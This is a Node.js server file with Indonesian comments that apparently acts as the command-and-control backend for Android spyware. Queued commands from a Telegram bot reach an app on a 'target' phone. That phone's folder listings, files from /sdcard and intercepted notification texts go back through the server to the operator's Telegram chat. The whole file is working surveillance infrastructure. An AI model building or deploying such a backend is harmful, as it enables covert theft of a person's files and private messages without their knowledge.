// ============================================================
// server.js — Remote Monitor + Telegram Webhook
// ============================================================
require('dotenv').config();
const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const cors = require('cors');
const multer = require('multer');
const path = require('path');
const fs = require('fs');
const Database = require('better-sqlite3');
const jwt = require('jsonwebtoken');
const { v4: uuidv4 } = require('uuid');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

const PORT = process.env.PORT || 3000;
const JWT_SECRET = process.env.JWT_SECRET || 'ganti-ini-rahasia';
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const CHAT_ID = process.env.CHAT_ID || '';
const DEVICE_TOKEN = process.env.DEVICE_TOKEN || 'ganti-token-device';

// ---------- DB ----------
const DB_PATH = process.env.DB_PATH || path.join(__dirname, 'database.db');
const db = new Database(DB_PATH);
db.pragma('journal_mode = WAL');
db.exec(`
  CREATE TABLE IF NOT EXISTS devices (
    id TEXT PRIMARY KEY,
    device_name TEXT,
    token TEXT UNIQUE,
    last_seen TEXT,
    created_at TEXT DEFAULT (datetime('now'))
  );
  CREATE TABLE IF NOT EXISTS commands (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT,
    type TEXT,
    params TEXT DEFAULT '{}',
    status TEXT DEFAULT 'pending',
    created_at TEXT DEFAULT (datetime('now'))
  );
  CREATE TABLE IF NOT EXISTS notifications (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT,
    package TEXT,
    text TEXT,
    timestamp TEXT DEFAULT (datetime('now'))
  );
`);

// ---------- Middleware ----------
app.use(cors());
app.use(express.json({ limit: '20mb' }));

const uploadDir = path.join(__dirname, 'uploads');
if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir);
app.use('/uploads', express.static(uploadDir));
app.use(express.static(path.join(__dirname, 'public')));

const upload = multer({ dest: uploadDir, limits: { fileSize: 50 * 1024 * 1024 } });

function authDevice(req, res, next) {
  const token = req.headers['x-device-token'];
  if (!token || token !== DEVICE_TOKEN) {
    return res.status(401).json({ error: 'Invalid device token' });
  }
  next();
}

// ---------- Telegram API ----------
async function tgApi(method, params) {
  try {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;
    const r = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(params)
    });
    return await r.json();
  } catch (e) {
    console.error('tgApi error:', e);
    return null;
  }
}

// ---------- Command queue ----------
function queueCommand(type, params) {
  const r = db.prepare(
    'INSERT INTO commands (device_id, type, params) VALUES (?, ?, ?)'
  ).run('default', type, JSON.stringify(params || {}));
  return r.lastInsertRowid;
}

// ---------- APK endpoints ----------

// APK polling command
app.get('/api/target/poll', authDevice, (req, res) => {
  try {
    const cmds = db.prepare(
      "SELECT * FROM commands WHERE status = 'pending' ORDER BY created_at ASC"
    ).all();
    if (cmds.length) {
      const ids = cmds.map(c => c.id);
      db.prepare(
        `UPDATE commands SET status = 'sent' WHERE id IN (${ids.map(() => '?').join(',')})`
      ).run(...ids);
    }
    res.json({ commands: cmds.map(c => ({ ...c, params: JSON.parse(c.params) })) });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'poll failed' });
  }
});

// APK kirim hasil folder
app.post('/api/target/result', authDevice, async (req, res) => {
  res.json({ ok: true });
  try {
    const { type, data } = req.body;

    if (type === 'folder_list') {
      const items = data.items || [];
      const path = data.path || '/sdcard';

      // Telegram limit callback_data 64 byte — kita pake index
      const buttons = items.slice(0, 20).map((item, i) => [{
        text: (item.is_dir ? '📁 ' : '📄 ') + item.name,
        callback_data: (item.is_dir ? 'd' : 'g') + i
      }]);

      // Simpen mapping index -> path buat callback
      global.lastFolder = global.lastFolder || {};
      items.forEach((item, i) => {
        global.lastFolder[i] = { path: path + '/' + item.name, is_dir: item.is_dir };
      });

      buttons.push([{ text: '⬅️ Kembali', callback_data: 'menu:folder' }]);

      await tgApi('sendMessage', {
        chat_id: CHAT_ID,
        text: `📁 ${path}\n${items.length} item`,
        reply_markup: { inline_keyboard: buttons }
      });
    } else if (type === 'file') {
      // data: { filename, url } — file udah diupload ke /uploads
      await tgApi('sendDocument', {
        chat_id: CHAT_ID,
        document: data.url,
        caption: '📄 ' + data.filename
      });
    } else if (type === 'error') {
      await tgApi('sendMessage', { chat_id: CHAT_ID, text: '❌ ' + data.message });
    }
  } catch (e) { console.error(e); }
});

// APK upload file
app.post('/api/target/upload', authDevice, upload.single('file'), async (req, res) => {
  try {
    if (!req.file) return res.status(400).json({ error: 'No file' });
    const filename = req.body.filename || req.file.originalname || 'file';
    const url = `${process.env.RAILWAY_PUBLIC_DOMAIN || 'https://namaproject.up.railway.app'}/uploads/${req.file.filename}`;
    res.json({ ok: true, url, filename });

    await tgApi('sendDocument', {
      chat_id: CHAT_ID,
      document: url,
      caption: '📄 ' + filename
    });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: 'upload failed' });
  }
});

// APK kirim notifikasi
app.post('/api/target/notif', authDevice, async (req, res) => {
  res.json({ ok: true });
  try {
    const { package: pkg, text } = req.body;
    db.prepare('INSERT INTO notifications (device_id, package, text) VALUES (?, ?, ?)')
      .run('default', pkg, text);
    await tgApi('sendMessage', {
      chat_id: CHAT_ID,
      text: `📩 ${pkg}\n${text}`
    });
  } catch (e) { console.error(e); }
});

// ---------- Telegram Webhook ----------

app.post('/webhook/telegram', async (req, res) => {
  res.sendStatus(200);
  try {
    const update = req.body;
    if (!update) return;

    const fromId = update.message?.chat?.id || update.callback_query?.message?.chat?.id;
    if (String(fromId) !== String(CHAT_ID)) return;

    if (update.message) {
      const text = update.message.text || '';
      if (text === '/start') {
        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: 'Pilih aksi:',
          reply_markup: {
            inline_keyboard: [
              [{ text: '📁 Folder', callback_data: 'menu:folder' }],
              [{ text: '📱 Status', callback_data: 'menu:status' }]
            ]
          }
        });
      } else if (text === '/status') {
        const last = db.prepare('SELECT last_seen FROM devices LIMIT 1').get();
        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: last ? `✅ Device online\nTerakhir: ${last.last_seen}` : '✅ Device online'
        });
      }
    }

    if (update.callback_query) {
      const cq = update.callback_query;
      await tgApi('answerCallbackQuery', { callback_query_id: cq.id });
      const data = cq.data;

      if (data === 'menu:folder') {
        queueCommand('list_folder', { path: '/sdcard' });
      } else if (data === 'menu:status') {
        await tgApi('sendMessage', { chat_id: CHAT_ID, text: '✅ Device online' });
      } else if (data.startsWith('d') || data.startsWith('g')) {
        const idx = parseInt(data.substring(1));
        const item = global.lastFolder?.[idx];
        if (!item) return;
        if (item.is_dir) {
          queueCommand('list_folder', { path: item.path });
        } else {
          queueCommand('get_file', { path: item.path });
        }
      }
    }
  } catch (e) { console.error(e); }
});

// ---------- WebSocket ----------
wss.on('connection', (ws) => { ws.on('close', () => {}); });

// ---------- Start ----------
server.listen(PORT, () => {
  console.log('🚀 Server jalan di port', PORT);
  console.log('🤖 Bot token:', BOT_TOKEN ? 'set' : 'TIDAK SET');
  console.log('💬 Chat ID:', CHAT_ID ? 'set' : 'TIDAK SET');
});
